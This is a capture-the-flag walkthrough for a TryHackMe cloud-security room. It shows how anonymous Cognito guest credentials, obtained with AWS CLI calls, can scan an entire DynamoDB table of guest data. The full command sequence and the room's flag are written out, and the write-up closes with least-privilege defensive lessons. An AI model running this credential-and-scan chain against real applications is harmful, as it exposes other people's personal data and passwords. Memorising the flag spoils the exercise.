# Complimentary

![121 Complimentary](../assets/hh-complimentary-0aee3d5a.jpg)

- **Room:** https://tryhackme.com/room/hh-complimentary-0aee3d5a
- **Difficulty:** Easy
- **Duration:** 60 min
- **Type:** Challenge — cloud security, AWS Cognito unauthenticated identity pool, over-permissive IAM role, DynamoDB table scan; Hacker Holidays 2026, Day 3
- **Creator:** Not stated on the room page
- **Official description:** "Install the free app and it hands your phone a set of cloud keys, the same set it hands everyone. They're read-only, but read-only of every guest's contacts, location, and passwords, not just Lambo's. She gave consent. Technically."

## Learning objectives

The room's official itinerary: track down the AWS mechanism issuing credentials behind the scenes, use those credentials to dump more than your own record from the app's DynamoDB table, and retrieve the flag from another guest's data. Skills exercised:

- Inspect client-side JavaScript of a serverless web app for AWS configuration.
- Recognise an Amazon Cognito Identity Pool with unauthenticated identities enabled.
- Obtain temporary AWS credentials as an anonymous guest and identify the IAM role they assume.
- Distinguish what an app *requests* (`GetItem` on its own key) from what its IAM role *permits* (`Scan` on the whole table).
- Understand least-privilege scoping for unauthenticated roles, including `dynamodb:LeadingKeys` conditions.

## Tools used

Browser with developer tools (Network / Sources / Console) or `curl`, and the AWS CLI (`aws cognito-identity`, `aws sts`, `aws dynamodb`). Optional: `jq` and `grep` to parse output. No VPN or target machine is needed — the target is a public S3-hosted static site.

## Diagrams

### Free app, free keys

```mermaid
flowchart TD
    A["Byte Lotus Wellness app<br/>S3 static site, no login"] --> B["app.js exposes Identity Pool ID,<br/>region and DynamoDB table name"]
    B --> C["Cognito Identity Pool issues<br/>temporary guest credentials"]
    C --> D["Assumed role:<br/>complimentary-cognito-unauth-role"]
    D --> E["App only calls GetItem<br/>on its own guest_id"]
    D --> F["Role also allows Scan<br/>on the whole table"]
    F --> G["All guest profiles returned,<br/>flag in guest-vip-042 notes"]
```

*Diagram: the app asks for one record, but the guest role it hands everyone can read them all. Diagram created for this writeup.*

### Attack chain

```mermaid
flowchart LR
    A[Read app.js] --> B[get-id]
    B --> C[get-credentials-for-identity]
    C --> D[sts get-caller-identity]
    D --> E[dynamodb scan]
    E --> F[Flag in another guest's notes]
```

*Diagram: four documented AWS API calls, no exploit required. Diagram created for this writeup.*

## Methodology

Lambo installed the Byte Lotus Wellness app because it was free: no account, no login screen, yet it still knows who she is. The target is the S3-hosted dashboard at `http://complimentary-wellness-app-332173347248.s3-website-us-east-1.amazonaws.com/`.

### 1. Visit the dashboard and read the client code

Opening the site shows a "free wellness dashboard" that sets you up as a guest on arrival, then reports it has no wellness data for you yet. There is no login form to test, so inspect what the page loads — the AWS JavaScript SDK and a custom `app.js`:

```bash
curl -s http://complimentary-wellness-app-332173347248.s3-website-us-east-1.amazonaws.com/app.js
```

The backend is described in a few lines:

```javascript
// No login screen on purpose: every visitor gets "free" AWS guest
// credentials from our Cognito Identity Pool so we can save wellness
// preferences without the friction of an account.
const IDENTITY_POOL_ID = "us-east-1:836c0949-292d-485b-b532-52d5ca7bb688";
const AWS_REGION = "us-east-1";
const TABLE_NAME = "complimentary-GuestWellnessProfiles";

AWS.config.region = AWS_REGION;
AWS.config.credentials = new AWS.CognitoIdentityCredentials({
  IdentityPoolId: IDENTITY_POOL_ID,
});
```

The app generates a random `guest-xxxxxxxx` ID, stores it in `localStorage` (`byteLotusGuestId`), then calls `dynamodb.getItem()` for that single `guest_id` — which is why a fresh visitor sees an empty dashboard. That answers the first objective: the mechanism issuing credentials behind the scenes is an **Amazon Cognito Identity Pool** with unauthenticated identities enabled. The pool ID is not a secret — it must ship to every browser — so security depends entirely on how tightly the attached IAM role is scoped.

### 2. Ask Cognito for guest credentials

Neither call needs authentication or request signing:

```bash
aws cognito-identity get-id \
  --identity-pool-id us-east-1:836c0949-292d-485b-b532-52d5ca7bb688 \
  --region us-east-1 --no-sign-request
```

This returns an `IdentityId`. Exchange it for temporary credentials:

```bash
aws cognito-identity get-credentials-for-identity \
  --identity-id <IdentityId from previous step> \
  --region us-east-1 --no-sign-request
```

AWS returns a working `AccessKeyId`, `SecretKey` and `SessionToken` with a short expiry. Load them into the environment:

```bash
export AWS_ACCESS_KEY_ID="<AccessKeyId>"
export AWS_SECRET_ACCESS_KEY="<SecretKey>"
export AWS_SESSION_TOKEN="<SessionToken>"
export AWS_DEFAULT_REGION=us-east-1
```

(Equivalently, the credentials the page itself obtained can be reused from the browser console via the already-initialised AWS SDK.)

### 3. Confirm which role you hold

```bash
aws sts get-caller-identity --region us-east-1
```

```text
"Arn": "arn:aws:sts::332173347248:assumed-role/complimentary-cognito-unauth-role/CognitoIdentityCredentials"
```

Every anonymous visitor is silently assumed into `complimentary-cognito-unauth-role`. The app only ever performs a scoped `GetItem`, but that is just how the app chooses to use its credentials — the real question is what the role's IAM policy permits.

### 4. Scan the whole table

Test whether the role is restricted to a single row by asking for everything:

```bash
aws dynamodb scan \
  --table-name complimentary-GuestWellnessProfiles \
  --region us-east-1
```

The scan succeeds — no `AccessDeniedException` — and returns every guest profile in the table, including names, emails, phone numbers, locations, notes and plaintext passwords. To locate the flag quickly:

```bash
aws dynamodb scan \
  --table-name complimentary-GuestWellnessProfiles \
  --region us-east-1 | grep -i "thm{"
```

### 5. Read the flag

One record, `guest-vip-042`, documents the vulnerability in its `notes` field:

```text
If you're reading this, the wellness app's guest role can read every
profile, not just its own. THM{fr33_app_fr33_d4t4!}
```

Submit the flag for the room's single question.

## All Questions & Answers

| Task | Question | Answer |
|------|----------|--------|
| 1 Hacker Holidays: Day 3 | What is the flag? | `THM{fr33_app_fr33_d4t4!}` |

Note: Verification — slug `hh-complimentary-0aee3d5a`, Easy difficulty and 60 min duration verified against the completed-room card; the room itself is categorised Cloud (AWS / Cognito / IAM Misconfiguration), Easy, 60 points, so the 60 on the room page is points, not minutes. A direct fetch of the official room page returned a generic room listing rather than the room content, so the description, briefing, itinerary and the single question were verified through multiple public walkthroughs quoting the room, which agree with each other; one walkthrough lists an older-looking room slug suffix (`hh-complimentary-05e0b604`), so the completed-card slug is used here. The Identity Pool ID, table name, assumed role, scan method and flag location (`guest-vip-042` notes) agree across walkthroughs. The flag value is shown unredacted in two walkthroughs and matches the partially masked forms (`THM{fr33_app…}`) in others, with no conflicting value. The three itinerary items are objectives, not separate questions.

## Key takeaways

- **Unauthenticated Cognito identities are a feature, not the bug** — the bug is what the attached IAM role lets anonymous credentials do. Write the unauthenticated role as if an attacker holds it, because anyone who loads the page does.
- **Client-side behaviour is not an authorisation control.** The app only *requested* its own `guest_id` via `GetItem`; nothing in IAM enforced that boundary, so swapping in `Scan` read the entire table.
- **Never grant `dynamodb:Scan` to a per-user role.** Fine-grained conditions like `dynamodb:LeadingKeys` can bind `GetItem`/`Query` to the caller's own Cognito identity (`${cognito-identity.amazonaws.com:sub}`), but `Scan` asks for no key and cannot be constrained to "only my rows".
- **Bind data to identity, not to a client-invented ID.** The `guest_id` was generated in the browser and unrelated to the Cognito identity, so even `GetItem` on another guest's key would have worked — an IDOR in cloud clothing.
- **Data minimisation matters:** plaintext passwords, phone numbers and precise locations in a table reachable by guest credentials turned a misconfiguration into a full guest-data breach. Hash passwords, and keep sensitive operations behind an authenticated API.

## Sources

- Official room: https://tryhackme.com/room/hh-complimentary-0aee3d5a
